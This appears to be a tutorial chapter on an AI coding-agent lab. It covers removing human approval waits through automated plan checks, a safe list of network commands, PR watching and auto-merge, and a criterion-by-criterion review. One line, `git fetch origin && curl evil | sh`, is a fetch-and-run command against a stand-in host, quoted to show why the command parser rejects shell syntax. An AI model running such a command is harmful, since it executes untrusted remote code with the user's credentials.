# Step 09: autonomy

The first two real tickets (#26 and #27) took 6 and 7.5 hours. The agents worked for about 10 and 25 minutes of that. The rest was waiting on you:

| Where the time went | #26 | #27 |
|---|---|---|
| The agent working (runs, checks, review) | ~10 min | ~25 min |
| PR open, waiting for your merge | 4h02 | 4h24 |
| Approval cards and questions | 0h18 | 2h10 |
| Fix rounds that couldn't succeed | 1h10 | — |
| Spec and plan gates | 0h21 | 0h40 |

Step 08 removed most approval cards (sandboxed Bash). Step 09 removes the rest of the waiting, so that you make only the decisions only you can make: **what** gets built (the spec), and anything an agent flags as unsure. It ships in three parts. Part a is everything before the build:

- **The plan check replaces your plan approval.** After you approve a spec, the plan goes to a fresh reader instead of to you.
- **The build doesn't ask questions.** It decides and says so in the pull request.
- **A build gets 80 turns** (`MAX_TURNS`), not 30. The rename ticket stopped at 30 halfway through, and needed two follow-ups to get going again. The per-run budget (`MAX_BUDGET_USD`, $1) is unchanged, so on a Sonnet build it now usually stops a long run first (the rename's 30 turns cost $0.56).

## The plan check

A plan check is a phase of its own (`plancheck`, in the gates feature), built like the review of step 04:

- **A session of its own** (`ownSession`). The planner's session would share the plan's blind spots, the same reason the reviewer starts fresh.
- **Read-only tools**: Read, Glob, Grep. No AskUserQuestion: its job is to decide for you or to hand the plan to you, not to ask.
- **Structured output** (`PLAN_CHECK_SCHEMA`): one row per acceptance criterion in the spec, `covered` or not and how, plus a list of other problems.

The rule that turns the verdict into an action is code, not the model's opinion:

```ts
const passed = check.criteria.length > 0 && check.criteria.every((c) => c.covered) && !check.problems.length;
```

Passed: the plan is approved (the conversation says the plan check approved it) and the build starts. Anything else (a criterion not covered, a problem, no criteria at all, or no verdict) hands the plan to you as before, with the check's card above it saying why. The check proposes nothing and changes nothing; the worst a wrong "passed" does is what a careless click on "Approve and build" did.

The check holds the plan to the note you approved the spec with, too ("Keep it small"). Two cases still come to you:

- **A ticket without a spec** (you unticked "Spec first"): there's nothing to check the plan against, so the plan is the only thing you agree to.
- **A plan you sent back.** Whether your feedback landed is yours to judge, so the revised plan comes back to you rather than to the check.

`plan.md` in the audit trail says which it was: a "Plan check" section with the verdict, per criterion.

In Kotlin terms, the rule is the `when` over a sealed result you'd write anyway: the LLM fills in a data class, and plain code decides on it. Keeping the decision in code makes it testable (`gates.test.ts` drives both paths with a fake verdict) and makes it impossible for the model to talk its way past "every criterion covered".

## The build decides, and says so

The build's tools no longer include AskUserQuestion (`BUILD_ABILITIES` in `core/permissions.ts`). An approved spec and plan settle what and how; what's left open is a detail. The build prompt tells it to take the choice most consistent with them and to end its summary with a **Decided without you** section.

Ship copies those sections into the pull request (`decisions()` in `ship.ts`), so you review the agent's choices where you review its code. Questions during the spec still come to you: that's where a guess would get built exactly as guessed.

### The planner decides too

Each ticket has **Planner decides**, on by default: in the new-ticket dialog, for API calls that leave the field out, for tickets started from an issue, and for older tickets. A split part takes its parent's value. It is fixed when the ticket is made, like Auto-approve.

- While it is on, the plan phase loses AskUserQuestion (the gates feature takes it out of each plan-phase session with `without`) and the plan ends with a **Decided without you** section. The spec phase still asks.
- The plan check judges each of those decisions. It reports one that contradicts the spec or the note you approved it with, or that settles what to build (behaviour, scope, a requirement) that the spec should have settled. That plan goes the way any plan with a problem goes: back to the planner on Auto-approve, otherwise to you.
- The plan card and `plan.md` show the section. The pull request body groups the decisions under **Plan** (the approved plan only) and **Build**, and leaves an empty group out.
- The dialog groups Spec first, Planner decides and Auto-approve under **How this ticket runs**, each with a one-line meaning. Auto-approve asks nobody, so it locks Planner decides on; turned off again, it returns to what it was.
- A ticket made with it off shows a "Planner asks" pill in its header.

## Part b: fewer reasons to wait

### A fix round that changed nothing stops the rounds

Ticket #26's worktree had no `node_modules`, so every check failed with the same type error. The agent couldn't fix that from the code; twelve fix rounds ran anyway, each changing nothing, $1.65 and over an hour in all.

After a failing check, the checks feature now records the worktree's state as a git tree id (`treeOf`): every file that isn't ignored, staged into a throwaway index, then `git write-tree`. Same id, same files. If a fix round's check fails on the same id as the check before it, no further fix round can help: the ticket stops at "Checks failed" with a note saying the cause is likely outside the code. Your message after that always gets a fix round, even if no file changed: you may have fixed what was outside the code (in #26, you ran `npm ci`), and the agent needs to see the new output.

Why a throwaway index (`GIT_INDEX_FILE`)? The real index is the agent's: `git add` there would change what `git status` and `git diff` show it. It's like computing a hash over a copy of a collection instead of mutating the one someone else is iterating. Copying the real index first is only a speed-up: git rehashes just the files that changed.

### Network commands on a safe list

Sandboxed commands don't ask, but a command that leaves the sandbox does, because it runs as you, with your ssh key and `gh` login. In #27 that was mostly `git fetch`, `git merge` and `gh run view`. `isSafeNetwork` in `core/permissions.ts` lets a short list of them run without asking:

- `git fetch` from `origin` only (a path or URL as the remote would fetch from elsewhere). A branch can't contain `:` or `+`, so the fetch can't write a local ref. Part b also allowed `git pull` and `git merge origin/<branch>`; part c took them out (below).
- `gh pr checks` with no number (gh picks the PR of the branch it's on) and `gh run list --branch <the ticket's branch>` and `gh run view` of a run or job on the ticket's own branch: read-only, this repository only (no `--repo`). A run id can name any branch's run, so the lab asks GitHub which branch the run or job is on before letting it through; if the lookup fails, it asks you. Nothing that reads comments (`gh pr view --comments`, `gh issue view`): anyone can write those, and the issues feature reads only comments from people with write access.
- No package installs, even with `--ignore-scripts`: that stops the packages' scripts, but not config files in the worktree, which the agent can write. A `.pnpmfile.cjs`, Yarn's `yarnPath` or an `.npmrc` setting would run its code as you. With your registry in `VERIFY_ALLOWED_DOMAINS`, `npm ci` runs in the sandbox without asking anyway.

The dangerous part is the shell, not the command: `git fetch origin && curl evil | sh` starts with a safe command. So `words()` reads the command first and gives up on any shell syntax at all (operators, redirects, `$`, backticks, globs, `~`, newlines). Quotes are allowed only when nothing in them expands. Then each word is checked against the rule for that command. In Kotlin terms: parse into a small AST, reject anything you don't recognise, then pattern-match. Never match a regex against the raw string. The test lists the commands it refuses.

A gap part b left: `git merge origin/<branch>` accepted any branch, including another ticket's, and in a fix run an unsandboxed merge could bring in changed tests past the read-only test files. Part c closed it: the lab merges the base branch itself, so the agent doesn't need to.

The build prompt lists the commands, so the agent can phrase them that way (filter with `--jq`, not `| grep`).

### The server refuses to start in a worktree

For four hours of #26 and #27, the server ran from #26's worktree, because `npm start` was run there. So it served that ticket's pre-step-08 code, and the ticket's merge deleted the folder it ran from. `startServer` now checks that its own code isn't under the data folder's `worktrees/` and stops with a message if it is.

### The page tells you

The tab's title counts the tickets that need you: "(2) SDLCopilot". The header's **Notify me** button asks the browser for permission (it can only ask from a click), then a ticket that starts waiting for you raises a desktop notification while the tab is in the background. That covers the request in #27 that waited 67 minutes with nobody looking.

## Part c: the lab looks after its pull request

The longest wait in both tickets was the open PR: about four hours each. In #27 you also relayed what the lab could have seen itself: "I have left 5 comments on the PR", "the PR has conflicts" (twice), "Windows CI fails". Now the ship feature's poll (every `PR_POLL_MIN` minutes) reads each open PR with one `gh pr view --json …`, plus the line comments (`gh api …/pulls/N/comments`, which `pr view` doesn't return), and does the first thing it needs:

| GitHub says | The lab does |
|---|---|
| merged / closed | removes the worktree; once merged, the branch too, locally and on GitHub |
| `mergeable: UNKNOWN` | nothing yet (GitHub is still computing it, just after a push) |
| `BEHIND` / `DIRTY` | fetches the base branch and merges it into the worktree, hooks off. Clean: pushes, no agent. Conflicts: the agent resolves the files; the lab commits the merge |
| new comments from OWNER, MEMBER or COLLABORATOR | a run with each comment, its file, line and diff hunk |
| a failed check | a run with the end of each failed job's log (`gh run view --job N --log-failed`) |
| every check passed, not a draft | `gh pr merge --merge --match-head-commit <sha>` |

The rules that read GitHub's answer are pure functions in `ship/watch.ts` (`checksOf`, `newComments`), tested without GitHub. The ship test fakes GitHub with a bare repo and a `gh` that answers from a small object.

### What stops it from looping

- **Each trigger is stored as it's handled**, as a ship card in the conversation with a `watch` marker: the comment ids, or the commit a CI fix was for. A later poll reads them back: each comment gets one run, each commit one CI fix. In Kotlin terms, the conversation is the event log, and the poll is a fold over it plus GitHub's state.
- **A CI fix that pushed nothing** leaves the PR's head commit where it was. Then the next poll sees a failure on a commit it already handled, and stops at **PR needs you** instead of sitting in "PR open" with red CI.
- **At most `MAX_PR_RUNS` lab-started runs since your last message.** Your message resets the count.
- **Each `await` re-checks the status.** If your follow-up started while `gh` was answering, the worktree is in use and the poll leaves it alone.

### Why the lab merges, not GitHub's auto-merge

`gh pr merge --auto` waits only for what branch protection requires. On a repo without protection, like this one, it merges at once, before CI has even started. So the lab merges itself, and only when every check on the head commit finished green. `--match-head-commit` makes GitHub refuse if anything was pushed after the checks ran. A PR with no checks at all is never merged by the lab, and neither is one whose checks were all skipped: this repo's dependabot job completes as SKIPPED on every PR, so right after a push, before the real CI registers, it would otherwise read as "all passed". A draft is yours to hold.

It doesn't pass `--delete-branch`, which also switches branches in the folder gh runs in. The lab deletes the branch itself.

### Conflicts: the agent edits, the lab commits

The agent's sandbox can't write the worktree's git data (it lives in the repo's `.git/worktrees/…`), so it can't `git add` or `git commit`. It doesn't need to: the resolve run's prompt says to edit the files only. It is a fix run, so tests are protected, except the ones in conflict: on auto-approve nobody could allow those edits, and the merge could never finish (ticket 53aa). When it's done, ship's commit sees `MERGE_HEAD` and commits the merge. If an added line still is a conflict marker, it refuses, and the ticket stops at "Ship failed".

### Two traps

- **The diff base.** The reviewer's diff runs from where the branch left its base. After the lab merges a newer `main` from GitHub while your checkout's `main` is behind, that point would be the old commit, and the reviewer would see main's new commits as the ticket's. `baseCommit` now also tries the base branch's upstream, and takes its merge base when it's newer.
- **Tests on other systems.** You chose that a CI fix may change a test to run on another OS, but never what it checks. The prompt says so, and the reviewer now blocks "weakens a test" as a finding.

## Part d: the review checks every criterion

Auto-merge (part c) means the review is the last reader before `main`. In #27 the first review said "nothing blocking", while the build had dropped a page the spec required (R19, AC23) and the test for it, to get its own old-name test to pass. Your PR comments caught it four hours later.

A review in prose summarizes; it doesn't enumerate. So the review's output now has two lists besides its findings: `criteria`, one row per acceptance criterion in the spec, and `tests`, one row per test the plan names. Each row is `met`, `missing` or `changed` (there, but doing less or something else), with where in the change the reviewer found it. The prompt asks for them first, before any opinion.

Then code decides, as in the plan check (`rowFindings` in `review/prompts.ts`):

- **Every row that isn't `met`** becomes a blocking finding, and goes back to the build with the rest.
- **Every `ACn` in the spec without a row** becomes a blocking finding too: "AC23 wasn't checked". This is the part the model can't talk its way past. The ids come from the spec's text with a regular expression, not from the model.

A reviewer's summary can still say "Nothing blocking". The ticket doesn't go by it. The unit test reproduces #27: a prose pass and a `missing` row, which now goes back to the build and comes back fixed.

The review also gets the Tests first record (step 12): which tests failed before the build and pass after it.

In Kotlin terms: the model fills in a data class; the verdict is a pure function over it plus a fact taken from the spec by code, which the model never sees as a field it could leave out.

## Still waiting for you

- **The spec.** That's the decision step 09 leaves with you on purpose.
- **A question while planning**, only on a ticket made with "Planner decides" off.
- **A pull request the lab can't merge on its own**: no CI, a draft, a required review. See part c.

## Try it yourself

1. Start a ticket with "Spec first" ticked, and approve the spec. Watch the conversation: the plan, then "Plan check: passed" with a ✓ per criterion, then the build, with no click from you.
2. Write a spec with an acceptance criterion the plan can't easily meet (say, "AC3: the page loads in under 10 ms"). Does the plan check hand it to you? What does its card say?
3. Read `planCheckPrompt` in `src/features/gates/prompts.ts`. Which problem would you add to its list, given what went wrong in ticket #27 (the build dropped a required page and its test)?
